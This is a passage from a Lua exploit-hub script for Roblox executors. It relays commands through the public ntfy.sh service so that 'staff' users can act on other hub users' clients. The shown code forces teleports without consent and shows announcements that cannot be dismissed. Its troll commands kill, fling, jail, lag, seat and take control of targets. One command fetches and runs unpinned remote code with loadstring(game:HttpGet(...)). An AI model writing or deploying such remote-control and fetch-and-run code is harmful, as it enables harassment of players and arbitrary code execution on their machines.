				Loader:Notify({ Title = "Admin", Content = "Could not reach the broadcast server (ntfy.sh). Other players will not see this. Check the console (F9) for the exact error.", Type = "Error", Duration = 6, Force = true })
			end)
			return payload.n, false
		end
		return payload.n, true
	end

	-- Receive: announcement ----------------------------------------------------------------------
	-- Big centered card (dark box, megaphone circle, title + line + text + progress bar) with an RGB
	-- border. While it is on screen everything outside gets blurred + dimmed; both go away when it ends.
	local showAnnouncement
	do
		local TweenService = game:GetService("TweenService")
		local RunService = game:GetService("RunService")
		local Lighting = game:GetService("Lighting")
		local ANN_RED, ANN_GREEN, ANN_BLUE = Color3.fromRGB(255, 0, 0), Color3.fromRGB(0, 255, 0), Color3.fromRGB(0, 0, 255)
		local function annCycle(t)
			t = t % 1
			if t < 1 / 3 then
				return ANN_RED:Lerp(ANN_GREEN, t * 3)
			elseif t < 2 / 3 then
				return ANN_GREEN:Lerp(ANN_BLUE, (t - 1 / 3) * 3)
			end
			return ANN_BLUE:Lerp(ANN_RED, (t - 2 / 3) * 3)
		end

		local annGui, annBlur, annSeq, annCurrent = nil, nil, 0, nil

		local function ensureAnnGui()
			if annGui and annGui.Parent then
				return
			end
			annGui = Instance.new("ScreenGui")
			annGui.Name = "VaelorAnnouncement"
			annGui.IgnoreGuiInset = true
			annGui.ResetOnSpawn = false
			annGui.DisplayOrder = 2000001
			annGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			local parent
			local okH, hui = pcall(function() return gethui() end)
			if okH and typeof(hui) == "Instance" then
				parent = hui
			else
				local okC, core = pcall(function() return game:GetService("CoreGui") end)
				parent = okC and core or game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui")
			end
			annGui.Parent = parent
		end

		local function showBlur()
			pcall(function()
				if not (annBlur and annBlur.Parent) then
					for _, v in ipairs(Lighting:GetChildren()) do
						if v.Name == "VaelorAnnounceBlur" then
							v:Destroy()
						end
					end
					annBlur = Instance.new("BlurEffect")
					annBlur.Name = "VaelorAnnounceBlur"
					annBlur.Size = 0
					annBlur.Parent = Lighting
				end
				TweenService:Create(annBlur, TweenInfo.new(0.35), { Size = 24 }):Play()
			end)
		end

		local function hideBlur()
			pcall(function()
				local b = annBlur
				if not b then
					return
				end
				annBlur = nil
				TweenService:Create(b, TweenInfo.new(0.35), { Size = 0 }):Play()
				task.delay(0.5, function()
					if b.Parent then
						b:Destroy()
					end
				end)
			end)
		end

		Loader:AddCleanup(function()
			pcall(function()
				if annGui then
					annGui:Destroy()
				end
				if annBlur then
					annBlur:Destroy()
				end
			end)
		end)

		showAnnouncement = function(rank, display, text, dur)
			dur = ANNOUNCE_TIME -- fixed 15 seconds, any other value (even from other clients) is ignored
			ensureAnnGui()
			annSeq += 1
			local mySeq = annSeq
			if annCurrent then
				annCurrent(true) -- a newer announcement replaces the old card (blur stays)
			end

			local cam = workspace.CurrentCamera
			local small = (cam and cam.ViewportSize.X or 800) < 700
			local iconSize = small and 60 or 84
			local titleSize = small and 17 or 24
			local textSize = small and 16 or 21

			local dim = create("Frame", {
				Name = "Dim",
				Size = UDim2.fromScale(1, 1),
				BackgroundColor3 = Color3.new(0, 0, 0),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ZIndex = 1,
				Parent = annGui,
			})
			local card = create("Frame", {
				Name = "Card",
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromScale(0.5, 0.5),
				Size = UDim2.new(0.92, 0, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundColor3 = Color3.fromRGB(10, 8, 8),
				BackgroundTransparency = 0.03,
				BorderSizePixel = 0,
				ZIndex = 2,
				Parent = dim,
			})
			create("UISizeConstraint", {
				MaxSize = Vector2.new(small and 430 or 720, 99999),
				MinSize = Vector2.new(0, small and 130 or 180),
				Parent = card,
			})
			addCorner(card, 18)
			local cardStroke = create("UIStroke", {
				Color = ANN_RED,
				Thickness = 3,
				ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
				Parent = card,
			})
			local scale = create("UIScale", { Scale = 0.8, Parent = card })

			-- megaphone circle (left)
			local iconFrame = create("Frame", {
				AnchorPoint = Vector2.new(0, 0.5),
				Position = UDim2.new(0, 16, 0.5, 0),
				Size = UDim2.fromOffset(iconSize, iconSize),
				BackgroundColor3 = Color3.fromRGB(70, 10, 10),
				BorderSizePixel = 0,
				ZIndex = 3,
				Parent = card,
			})
			addCorner(iconFrame, UDim.new(1, 0))
			local iconStroke = create("UIStroke", { Color = ANN_RED, Thickness = 2.5, Parent = iconFrame })
			create("TextLabel", {
				Size = UDim2.fromScale(1, 1),
				BackgroundTransparency = 1,
				Text = "📢",
				TextSize = small and 28 or 40,
				Font = Enum.Font.GothamBold,
				TextColor3 = Color3.new(1, 1, 1),
				ZIndex = 4,
				Parent = iconFrame,
			})

			-- body (right): title, line, message, sender, progress bar
			local body = create("Frame", {
				Size = UDim2.new(1, 0, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundTransparency = 1,
				ZIndex = 3,
				Parent = card,
			})
			create("UIPadding", {
				PaddingLeft = UDim.new(0, iconSize + 32),
				PaddingRight = UDim.new(0, 18),
				PaddingTop = UDim.new(0, 16),
				PaddingBottom = UDim.new(0, 18),
				Parent = body,
			})
			create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = body })

			local function lbl(order, txt, size, color, font)
				return create("TextLabel", {
					LayoutOrder = order,
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1,
					Text = txt,
					TextColor3 = color,
					Font = font,
					TextSize = size,
					TextWrapped = true,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextYAlignment = Enum.TextYAlignment.Top,
					ZIndex = 4,
					Parent = body,
				})
			end
			local title = lbl(1, "ANNOUNCE OF [ VÆLOR " .. tostring(rank) .. " ]", titleSize, Color3.fromRGB(255, 120, 120), Enum.Font.GothamBold)
			local line = create("Frame", {
				LayoutOrder = 2,
				Size = UDim2.new(1, 0, 0, 2),
				BackgroundColor3 = ANN_RED,
				BorderSizePixel = 0,
				ZIndex = 4,
				Parent = body,
			})
			lbl(3, tostring(text), textSize, Color3.new(1, 1, 1), Enum.Font.Gotham)
			lbl(4, "— " .. tostring(display), small and 12 or 14, Color3.fromRGB(170, 170, 176), Enum.Font.GothamMedium)

			local track = create("Frame", {
				LayoutOrder = 100,
				Size = UDim2.new(1, 0, 0, small and 5 or 6),
				BackgroundColor3 = Color3.fromRGB(40, 20, 20),
				BorderSizePixel = 0,
				ZIndex = 4,
				Parent = body,
			})
			addCorner(track, UDim.new(1, 0))
			local fill = create("Frame", {
				Size = UDim2.fromScale(1, 1),
				BackgroundColor3 = ANN_RED,
				BorderSizePixel = 0,
				ZIndex = 5,
				Parent = track,
			})
			addCorner(fill, UDim.new(1, 0))

			-- RGB cycle: border, icon ring, title, line, progress bar
			local conn
			conn = RunService.Heartbeat:Connect(function()
				if not card.Parent then
					conn:Disconnect()
					return
				end
				local c = annCycle(os.clock() / 3)
				cardStroke.Color = c
				iconStroke.Color = c
				iconFrame.BackgroundColor3 = c:Lerp(Color3.new(0, 0, 0), 0.65)
				title.TextColor3 = c:Lerp(Color3.new(1, 1, 1), 0.4)
				line.BackgroundColor3 = c
				fill.BackgroundColor3 = c
			end)

			-- appear: blur + dim outside, card pops in
			showBlur()
			TweenService:Create(dim, TweenInfo.new(0.3), { BackgroundTransparency = 0.5 }):Play()
			TweenService:Create(scale, TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { Scale = 1 }):Play()
			TweenService:Create(fill, TweenInfo.new(dur, Enum.EasingStyle.Linear), { Size = UDim2.fromScale(0, 1) }):Play()

			local alive = true
			local function finish(instant)
				if not alive then
					return
				end
				alive = false
				if conn then
					conn:Disconnect()
				end
				if annCurrent == finish then
					annCurrent = nil
				end
				if instant then
					dim:Destroy()
					return
				end
				TweenService:Create(scale, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), { Scale = 0.7 }):Play()
				TweenService:Create(dim, TweenInfo.new(0.3), { BackgroundTransparency = 1 }):Play()
				task.delay(0.35, function()
					dim:Destroy()
				end)
			end
			annCurrent = finish

			-- cannot be dismissed: it stays until its timer (progress bar) runs out, then blur goes too
			task.delay(dur, function()
				finish(false)
				if mySeq == annSeq then
					hideBlur()
				end
			end)

			Loader:Log("Announcement from " .. tostring(display) .. ": " .. tostring(text), "Info")
		end
	end

	-- Receive: call -> "Server Invite" (Teleport / Decline) --------------------------------------
	local function showCall(data)
		-- OWNER / ADMIN call: nobody can decline, everyone is teleported automatically.
		-- (set FORCE_JOIN = false to bring the Decline card back for staff receivers)
		local FORCE_JOIN = true
		if FORCE_JOIN or not isStaff then
			if activeCall then
				return
			end
			activeCall = true
			local callName = string.sub(tostring(data.display or data.name), 1, 40)
			Loader:Notify({ Title = "Joining", Content = callName .. " called you. Teleporting...", Type = "Info", Duration = 3, Force = true })
			task.spawn(function()
				pcall(post, { c = "resp", ref = data.n, r = "accept" })
				task.wait(1.5)
				pcall(function()
					InfoTeleport:TeleportToPlaceInstance(data.place, data.job, LocalPlayer)
				end)
				task.wait(8)
				activeCall = false
			end)
			return
		end

		if activeCall or cardCount() >= MAX_CARDS then
			return
		end
		activeCall = true
		local place, job = data.place, data.job
		local rank = Library.GetCardTitle(data.name)
		local display = string.sub(tostring(data.display or data.name), 1, 40)

		local answered = false
		local function answer(result, dismiss)
			if answered then
				return
			end
			answered = true
			activeCall = false
			dismiss()
			task.spawn(function()
				pcall(post, { c = "resp", ref = data.n, r = result })
				if result == "accept" then
					Loader:Notify({ Title = "Joining", Content = "Teleporting to " .. display .. "...", Type = "Info", Duration = 3 })
					pcall(function()
						InfoTeleport:TeleportToPlaceInstance(place, job, LocalPlayer)
					end)
				end
			end)
		end

		-- rank in the title (OWNER / ADMIN) comes from whoever sent the invite
		buildInviteCard(
			rank,
			Library.GetCardColor(data.name) or theme.Accent,
			display,
			data.name,
			clean(data.text),
			CALL_TIMEOUT,
			function(dismiss) answer("accept", dismiss) end,
			function(dismiss) answer("decline", dismiss) end
		)

		task.delay(CALL_TIMEOUT, function()
			if not answered then
				answered = true
				activeCall = false
			end
		end)
	end

	-- Receive: giveaway (IY-style card + message in Global Chat) --------------------------------
	local giveawayStates = {}

	local function notifyListeners(st, status)
		for _, fn in ipairs(st.listeners) do
			pcall(fn, status)
		end
	end

	-- One join function used by BOTH the popup button and the chat button
	local function joinGiveaway(id)
		local st = giveawayStates[id]
		if not st or st.joined or st.joining or os.clock() > st.endsAt then
			return
		end
		st.joining = true
		notifyListeners(st, "joining")
		task.spawn(function()
			-- giveaway prize = PREMIUM title (OWNER / ADMIN / VIP keep what they have, never downgraded)
			local current = Library.GetCardTitle(LocalPlayer.Name)
			local keepsRank = current == "OWNER" or current == "ADMIN" or current == "VIP"
			local ok = keepsRank or saveVip(myLower, "giveaway", nil, "PREMIUM")
			st.joining = false
			if ok then
				st.joined = true
				pcall(post, { c = "join", ref = id })
				pcall(Library.PostSystem, "gw") -- "USER PARTICIPATED IN GIVEAWAY" in Global Chat
				if not keepsRank and Library.RefreshTags then
					pcall(Library.RefreshTags)
				end
				Loader:Notify({ Title = "Giveaway", Content = keepsRank and "You joined the giveaway!" or "You joined and received the PREMIUM title!", Type = "Success", Duration = 6, Force = true })
			else
				Loader:Notify({ Title = "Giveaway", Content = "Could not join, try again.", Type = "Error", Duration = 4 })
			end
			notifyListeners(st, ok and "joined" or "failed")
		end)
	end

	-- Giveaway received: message in Global Chat (with Join button) + IY-style popup
	local function registerGiveaway(data, display, rank)
		local dur = math.clamp(tonumber(data.dur) or 60, 10, 600)
		local st = {
			endsAt = os.clock() + dur,
			listeners = {},
			joined = Library.VipSet[myLower] == true or Library.TitleSets.PREMIUM[myLower] == true,
			joining = false,
		}
		giveawayStates[data.n] = st

		if Library.ChatLog then
			local entry = Library.ChatLog:AddGiveaway(display, rank, st.endsAt, function()
				joinGiveaway(data.n)
			end, st.joined)
			if entry then
				table.insert(st.listeners, entry.SetState)
			end
		end
		if cardCount() < MAX_CARDS then
			local _, _, joinBtn = buildIYCard(
				"Giveaway",
				"An " .. string.lower(rank) .. " " .. display .. " started a giveaway. Participate to get the PREMIUM title!",
				st.joined and "Participated" or "Participate", "Decline", dur,
				function() joinGiveaway(data.n) end,
				function(dismiss) dismiss() end
			)
			table.insert(st.listeners, function(status)
				if not joinBtn.Parent then
					return
				end
				if status == "joining" then
					joinBtn.Text = "Participating..."
				elseif status == "joined" then
					joinBtn.Text = "Participated"
				elseif not st.joined then
					joinBtn.Text = "Participate"
				end
			end)
		end
	end

	-- Receive: warning (cannot be dismissed, stays for its timer) -------------------------------
	local function showWarn(rank, display, text)
		if cardCount() >= MAX_CARDS then
			return
		end
		local _, body = buildCard(theme.Warning, "WARNING FROM [ VÆLOR " .. rank .. " ]", "⚠️", 12)
		addLabel(body, 3, text, 14, theme.Text)
		addLabel(body, 4, "— " .. display, 11, theme.SubText)
	end

	-- Receive: backrooms. Builds a local yellow room high above the map, moves the target in,
	-- and brings them back to the exact old spot after `sec` seconds (or on /unbackrooms) -------
	local backroomsToken = 0
	local backroomsExit = nil
	local function leaveBackrooms()
		if backroomsExit then
			backroomsToken += 1
			local fn = backroomsExit
			backroomsExit = nil
			pcall(fn)
		end
	end
	local function sendToBackrooms(sec, byName)
		local char = LocalPlayer.Character
		local root = char and char:FindFirstChild("HumanoidRootPart")
		if not root then
			return
		end
		leaveBackrooms()
		backroomsToken += 1
		local mine = backroomsToken
		local returnCF = root.CFrame

		local origin = Vector3.new(0, 4000, 0)
		local room, spawnPos = Library.BuildBackrooms(origin)
		room.Name = "VaelorBackrooms"
		room.Parent = workspace

		root.AssemblyLinearVelocity = Vector3.zero
		root.CFrame = CFrame.new(spawnPos)
		Loader:Notify({
			Title = "Backrooms",
			Content = (byName and (tostring(byName) .. " sent you") or "You were sent") .. " to the Backrooms for " .. sec .. "s.",
			Type = "Warning",
			Duration = 4,
			Force = true,
		})

		backroomsExit = function()
			local r = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if r and (r.Position - origin).Magnitude < 450 then
				r.AssemblyLinearVelocity = Vector3.zero
				r.CFrame = returnCF
			end
			room:Destroy()
		end
		task.delay(sec, function()
			if backroomsToken == mine then
				leaveBackrooms()
				Loader:Notify({ Title = "Backrooms", Content = "You escaped the Backrooms.", Type = "Success", Duration = 3, Force = true })
			end
		end)
	end
	Loader:AddCleanup(leaveBackrooms)

	-- Receive: bring (same server only). No request: the player is teleported right away ----------
	local function showBring(data)
		local x, y, z = tonumber(data.x), tonumber(data.y), tonumber(data.z)
		if not (x and y and z) or math.abs(x) > 100000 or math.abs(y) > 100000 or math.abs(z) > 100000 then
			return
		end
		local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
		if not root then
			return
		end
		root.CFrame = CFrame.new(x, y + 3, z)
		Loader:Notify({
			Title = "Bring",
			Content = tostring(data.display or data.name) .. " brought you to them.",
			Type = "Info",
			Duration = 3,
			Force = true,
		})
	end

	Library.Adm.Verifies = {} -- running /verify pings: id -> { job, names, uids }

	-- Lyra-style target commands (ported from Lyra_Admin__1_.lua). Now also allowed for ADMIN (see Library.Adm.Allowed), except mute/unmute/ban/unban:
	-- Each handler runs only on the TARGET's client; an ADMIN still can never target OWNER / CO OWNER.
	-- Each handler runs only on the TARGET's client (handle() checks data.target == you).
	Library.Adm.Troll = (function()
		local T, S, tok, conns = {}, {}, {}, {}
		local GONER_R6_URL = "https://github.com/contateste8/R6Convert/raw/refs/heads/main/R6Converter.txt" -- from Lyra_Admin__1_.lua
		local Players = game:GetService("Players")
		local RunService = game:GetService("RunService")
		local Debris = game:GetService("Debris")
		local lp = Players.LocalPlayer

		local function hrp()
			local c = lp.Character
			return c and c:FindFirstChild("HumanoidRootPart")
		end
		local function hum()
			local c = lp.Character
			return c and c:FindFirstChildOfClass("Humanoid")
		end
		local function loop(key, step, fn)
			tok[key] = (tok[key] or 0) + 1
			local mine = tok[key]
			task.spawn(function()
				while tok[key] == mine and lp.Parent do
					pcall(fn)
					task.wait(step)
				end
			end)
		end
		local function stop(key)
			tok[key] = (tok[key] or 0) + 1
		end

		-- cage used by /jail invisible and /punish
		local function uncage(key, restore)
			local d = S[key]
			if not d then
				return
			end
			S[key] = nil
			if d.model then
				d.model:Destroy()
			end
			local root = hrp()
			if restore and root then
				root.CFrame = CFrame.new(d.orig)
			end
		end
		local function cage(key, size, visible, at)
			local root = hrp()
			if not root then
				return
			end
			uncage(key, false)
			local d = { orig = root.Position }
			S[key] = d
			local base = (at or root.Position) - Vector3.new(0, 3, 0)
			local center = base + Vector3.new(0, size / 2, 0)
			local model = Instance.new("Model")
			model.Name = (visible and "Punishment_" or "InvisibleJail_") .. lp.Name
			local function wall(sz, pos)
				local p = Instance.new("Part")
				p.Size = sz
				p.Position = pos
				p.Anchored = true
				p.CanCollide = true
				p.CastShadow = false
				p.Material = Enum.Material.Plastic
				p.Color = Color3.fromRGB(255, 255, 255)
				p.Transparency = visible and 0.3 or 1
				if visible then
					for _, face in ipairs(Enum.NormalId:GetEnumItems()) do
						local dec = Instance.new("Decal")
						dec.Face = face
						dec.Texture = "rbxassetid://7409940017"
						dec.Transparency = 0.1
						dec.Parent = p
					end
				end
				p.Parent = model
			end
			wall(Vector3.new(size, 0.5, size), base)
			wall(Vector3.new(size, 0.5, size), base + Vector3.new(0, size, 0))
			wall(Vector3.new(0.5, size, size), base + Vector3.new(size / 2, size / 2, 0))
			wall(Vector3.new(0.5, size, size), base + Vector3.new(-size / 2, size / 2, 0))
			wall(Vector3.new(size, size, 0.5), base + Vector3.new(0, size / 2, size / 2))
			wall(Vector3.new(size, size, 0.5), base + Vector3.new(0, size / 2, -size / 2))
			model.Parent = workspace
			d.model = model
			root.CFrame = CFrame.new(center)
			task.spawn(function()
				while S[key] == d and lp.Parent do
					local r = hrp()
					if r and (r.Position - center).Magnitude > (size / 2) - 1 then
						r.CFrame = CFrame.new(center)
					end
					task.wait(0.1)
				end
			end)
		end

		local function ignite()
			local c, h = lp.Character, hum()
			if not (c and h) then
				return
			end
			local f = Instance.new("Fire")
			f.Parent = c:FindFirstChild("HumanoidRootPart") or c:FindFirstChild("Torso") or c:FindFirstChildWhichIsA("BasePart")
			h:TakeDamage(100)
		end

		T.ijail = function()
			cage("ijail", 8, false)
		end
		T.unijail = function()
			uncage("ijail", true)
		end
		-- the punish spot (1159, 1727, 421) is the coordinate hard-coded in Lyra: it only makes sense in the map Lyra was written for
		T.punish = function()
			cage("punish", 12, true, Vector3.new(1159, 1727, 421))
		end
		T.unpunish = function()
			uncage("punish", true)
		end

		T.explode = function()
			local root, h = hrp(), hum()
			if not root then
				return
			end
			local ex = Instance.new("Explosion")
			ex.Position = root.Position
			ex.BlastPressure = 500000
			ex.BlastRadius = 10
			ex.DestroyJointRadiusPercent = 0
			ex.Parent = workspace
			for _ = 1, 8 do
				local p = Instance.new("Part")
				p.Size = Vector3.new(2, 2, 2)
				p.Position = root.Position + Vector3.new(math.random(-8, 8), math.random(0, 12), math.random(-8, 8))
				p.Anchored = false
				p.CanCollide = false
				p.Material = Enum.Material.Neon
				p.Color = Color3.fromRGB(100, 100, 255)
				p.Parent = workspace
				local bv = Instance.new("BodyVelocity")
				bv.Velocity = Vector3.new(math.random(-80, 80), math.random(30, 100), math.random(-80, 80))
				bv.MaxForce = Vector3.new(1e5, 1e5, 1e5)
				bv.Parent = p
				Debris:AddItem(p, 3)
			end
			if h then
				h.Health = 0
			end
		end

		T.fling = function()
			local root = hrp()
			if root then
				game:GetService("TweenService"):Create(root, TweenInfo.new(1, Enum.EasingStyle.Linear), { CFrame = CFrame.new(0, 100000, 0) }):Play()
			end
		end

		-- the troll spot (799, -9, 482) is the coordinate hard-coded in Lyra: map-specific
		T.tptroll = function()
			local root = hrp()
			if not root then
				return
			end
			local back = root.Position
			root.CFrame = CFrame.new(799, -9, 482)
			task.delay(3, function()
				local r = hrp()
				if r then
					r.CFrame = CFrame.new(back)
				end
			end)
		end

		T.float = function()
			local root, h = hrp(), hum()
			if not (root and h) then
				return
			end
			h.WalkSpeed = 0
			h.JumpHeight = 0
			local bv = Instance.new("BodyVelocity")
			bv.Name = "FloatVelocity"
			bv.MaxForce = Vector3.new(0, math.huge, 0)
			bv.Velocity = Vector3.new(0, 10, 0)
			bv.Parent = root
			local maxY = root.Position.Y + 50
			local conn
			conn = RunService.Heartbeat:Connect(function()
				if not (root.Parent and h.Parent) then
					bv:Destroy()
					conn:Disconnect()
					return
				end
				if root.Position.Y >= maxY then
					bv:Destroy()
					conn:Disconnect()
					h.Health = 0
				end
			end)
		end

		T.lag = function()
			if not hrp() then
				return
			end
			for _ = 1, 50 do
				task.spawn(pcall, function()
					local r = hrp()
					if r then
						local ex = Instance.new("Explosion")
						ex.Position = r.Position + Vector3.new(math.random(-10, 10), math.random(0, 5), math.random(-10, 10))
						ex.BlastRadius = 20
						ex.BlastPressure = 1000000
						ex.Parent = workspace
					end
				end)
			end
			for _ = 1, 25 do
				task.spawn(pcall, function()
					local r = hrp()
					if not r then
						return
					end
					local p = Instance.new("Part")
					p.Size = Vector3.new(5, 5, 5)
					p.Position = r.Position + Vector3.new(math.random(-20, 20), math.random(0, 10), math.random(-20, 20))
					p.Anchored = false
					p.CanCollide = true
					p.Material = Enum.Material.Neon
					p.Color = Color3.fromRGB(255, 0, 0)
					p.Parent = workspace
					local bv = Instance.new("BodyVelocity")
					bv.Velocity = Vector3.new(math.random(-100, 100), math.random(50, 200), math.random(-100, 100))
					bv.MaxForce = Vector3.new(1e6, 1e6, 1e6)
					bv.Parent = p
					Debris:AddItem(p, 5)
				end)
			end
		end

		T.loopkill = function()
			loop("kill", 1, function()
				local h = hum()
				if h then
					h.Health = 0
				end
			end)
		end
		T.unloopkill = function()
			stop("kill")
		end

		-- the sender (data.name) must be in your server: you are pulled to 5 studs in front of them every 0.5s
		T.loopbring = function(data)
			local sender = Players:FindFirstChild(tostring(data.name or ""))
			if not sender then
				return
			end
			loop("bring", 0.5, function()
				if not sender.Parent then
					stop("bring")
					return
				end
				local sr = sender.Character and sender.Character:FindFirstChild("HumanoidRootPart")
				local r = hrp()
				if sr and r then
					r.CFrame = sr.CFrame * CFrame.new(0, 0, -5)
				end
			end)
		end
		T.unloopbring = function()
			stop("bring")
		end

		-- /control: the target's character copies the sender's movement (sender must be in the same server, because the
		-- target reads the sender's replicated character). Lyra's update log only says "Add Control", no code, so this
		-- behaviour is my design. The jump threshold (vertical speed > 25) and the 1 stud/s walk threshold are uncalibrated.
		local function uncontrol()
			pcall(function()
				RunService:UnbindFromRenderStep("VaelorControl")
			end)
		end
		T.control = function(data)
			local sender = Players:FindFirstChild(tostring(data.name or ""))
			if not sender or sender == lp then
				return
			end
			uncontrol()
			-- bound after the default control script (Last priority), otherwise it would overwrite our Move every frame
			RunService:BindToRenderStep("VaelorControl", Enum.RenderPriority.Last.Value, function()
				local sr = sender.Character and sender.Character:FindFirstChild("HumanoidRootPart")
				local h = hum()
				if not sender.Parent then
					uncontrol()
					return
				end
				if not (sr and h) then
					return
				end
				local v = sr.AssemblyLinearVelocity
				local flat = Vector3.new(v.X, 0, v.Z)
				if flat.Magnitude > 1 then
					h:Move(flat.Unit, false)
				else
					h:Move(Vector3.zero, false)
				end
				if v.Y > 25 then
					h.Jump = true
				end
			end)
		end
		T.uncontrol = uncontrol

		T.forcesit = function()
			local h = hum()
			if h then
				h.Sit = true
			end
		end
		T.loopsit = function()
			loop("sit", 0.5, function()
				local h = hum()
				if h then
					h.Sit = true
				end
			end)
		end
		T.unloopsit = function()
			stop("sit")
		end

		T.fire = ignite
		T.loopfire = function()
			loop("fire", 1, ignite)
		end
		T.unloopfire = function()
			stop("fire")
		end

		-- /goner: needs the Goner remotes of the game Lyra was written for (ReplicatedStorage.Remotes.*, RE["1Gu1nSound1s"]).
		-- Without them nothing happens (the R6Converter download at the end only runs after the remotes check).
		T.goner = function()
			local RS = game:GetService("ReplicatedStorage")
			local R, RE = RS:FindFirstChild("Remotes"), RS:FindFirstChild("RE")
			if not (R and RE and R:FindFirstChild("ChangeCharacterBody") and R:FindFirstChild("Wear")
				and R:FindFirstChild("ChangeBodyColor") and R:FindFirstChild("ApplyEmmiter")
				and R:FindFirstChild("ResetCharacterAppearance") and RE:FindFirstChild("1Gu1nSound1s"))
			then
				Loader:Notify({ Title = "Goner", Content = "This game has no Goner remotes, so nothing happened.", Type = "Info", Duration = 4, Force = true })
				return
			end
			task.spawn(function()
				R.ChangeCharacterBody:InvokeServer({ 116253341067642, 110703630520331, 119263803737569, 99234191703566, 99948897896884, 0 })
				task.wait(3)
				local h = (lp.Character or lp.CharacterAdded:Wait()):WaitForChild("Humanoid")
				local anim = Instance.new("Animation")
				anim.AnimationId = "rbxassetid://4686925579"
				h:LoadAnimation(anim):Play()
				h.WalkSpeed = 0
				task.wait(2)

				task.wait(0.1)
				local backpack = lp:WaitForChild("Backpack")
				local punch = Instance.new("Tool")
				punch.Name = "Punch"
				punch.RequiresHandle = true
				punch.CanBeDropped = false
				punch.Parent = backpack
				local handle = Instance.new("Part")
				handle.Name = "Handle"
				handle.Size = Vector3.new(1, 1, 1)
				handle.Transparency = 1
				handle.CanCollide = false
				handle.Anchored = false
				handle.Parent = punch
				punch.Activated:Connect(function()
					local ch = lp.Character
					local hh = ch and ch:FindFirstChildOfClass("Humanoid")
					if not hh then
						return
					end
					local animator = hh:FindFirstChild("Animator")
					if not animator then
						animator = Instance.new("Animator")
						animator.Parent = hh
					end
					local pa = Instance.new("Animation")
					pa.AnimationId = "rbxassetid://846744780"
					local track = animator:LoadAnimation(pa)
					track.Looped = false
					track:Play()
				end)
				for i, soundId in ipairs({ 2291326370, 2316600989, 2316601464, 2291325961, 2290634374, 2737898305, 2291326656 }) do
					local st = Instance.new("Tool")
					st.Name = "Sound " .. i
					st.RequiresHandle = false
					st.Parent = backpack
					st.Equipped:Connect(function()
						RE["1Gu1nSound1s"]:FireServer(workspace, soundId, 1)
						local s = Instance.new("Sound")
						s.SoundId = "rbxassetid://" .. soundId
						s.Parent = workspace
						s.Volume = 0.3
						s.PlaybackSpeed = 1
						s:Play()
						Debris:AddItem(s, 3)
					end)
				end

				-- appearance: wear the current accessories again, then the Goner set
				for _, acc in ipairs(h:GetAppliedDescription():GetAccessories(true)) do
					if acc.AssetId then
						R.Wear:InvokeServer(tonumber(acc.AssetId))
					end
				end
				task.wait()
				for _, id in ipairs({ 17771175724, 17822722698, 17822749561, 17772174303, 17770317484, 4586060885, 6913613757 }) do
					R.Wear:InvokeServer(id)
				end
				R.ChangeBodyColor:FireServer("Really black")
				task.wait(0.1)
				R.ApplyEmmiter:InvokeServer(18635845425, "087SmokeBlack")

				task.wait(1)
				local h2 = (lp.Character or lp.CharacterAdded:Wait()):WaitForChild("Humanoid")
				for _, track in pairs(h2:GetPlayingAnimationTracks()) do
					track:Stop()
				end
				h2.WalkSpeed = 16
				task.wait(0.1)
				if conns.goner then
					conns.goner:Disconnect()
				end
				conns.goner = lp.CharacterAdded:Connect(function(newChar)
					newChar:WaitForChild("Humanoid")
					R.ResetCharacterAppearance:FireServer()
					R.ApplyEmmiter:InvokeServer(18610639786, "0001Remove")
				end)
				task.wait()
				-- same line as in Lyra: runs the script at GONER_R6_URL (unpinned "main" branch: whoever controls that repo controls this code)
				pcall(function()
					loadstring(game:HttpGet(GONER_R6_URL))()
				end)
			end)
		end

		Loader:AddCleanup(function()
			uncage("ijail", true)
			uncage("punish", true)
			uncontrol()
			for k in pairs(tok) do
				stop(k)
			end
			if conns.goner then
				conns.goner:Disconnect()
			end
		end)
		return T
	end)()

	-- Handle commands ----------------------------------------------------------------------------
	local function handle(data)
		local cmd = data.c

		if cmd == "resp" then
			if myCalls[data.ref] then
				if data.r == "accept" then
					acceptedCount += 1
				else
					declinedCount += 1
				end
				if acceptedStat then
					acceptedStat:SetValue(tostring(acceptedCount), theme.Success)
				end
				if declinedStat then
					declinedStat:SetValue(tostring(declinedCount), theme.Warning)
				end
			end
			return
		end

		if cmd == "join" then
			if myGiveaways[data.ref] then
				giveawayJoined[data.ref] = giveawayJoined[data.ref] or {}
				local uid = tonumber(data.uid)
				if uid and not giveawayJoined[data.ref][uid] then
					giveawayJoined[data.ref][uid] = true
					joinedCount += 1
					if joinStat then
						joinStat:SetValue(tostring(joinedCount), theme.Success)
					end
				end
			end
			return
		end

		if cmd == "pollr" then
			local poll = myPolls[data.ref]
			local uid = tonumber(data.uid)
			if poll and uid and not poll.voted[uid] and (data.v == "yes" or data.v == "no") then
				poll.voted[uid] = true
				poll[data.v] += 1
			end
			return
		end

		if cmd == "verifyr" then
			local v = Library.Adm.Verifies[data.ref]
			local uid = tonumber(data.uid)
			if v and uid and data.job == v.job and not v.uids[uid] then
				v.uids[uid] = true
				local who = string.sub(tostring(data.display or data.name), 1, 40) .. " (@" .. string.sub(tostring(data.name), 1, 20) .. ")"
				table.insert(v.names, who)
				if #v.names <= 10 then -- live "verified" message for every hub user that answers
					Loader:Notify({ Title = "Verified", Content = who .. " is using VAELOR HUB - verified", Type = "Success", Duration = 4, Force = true })
				end
			end
			return
		end

		if cmd == "verify" then
			-- only a staff member's ping is answered, and only by hub users in the same server;
			-- the random delay spreads the replies so ntfy does not rate-limit them
			if type(data.job) == "string" and data.job == game.JobId
				and tonumber(data.uid) ~= LocalPlayer.UserId
				and isStaffName(data.name)
			then
				task.spawn(function()
					task.wait(math.random() * 3)
					pcall(post, { c = "verifyr", ref = data.n, job = game.JobId })
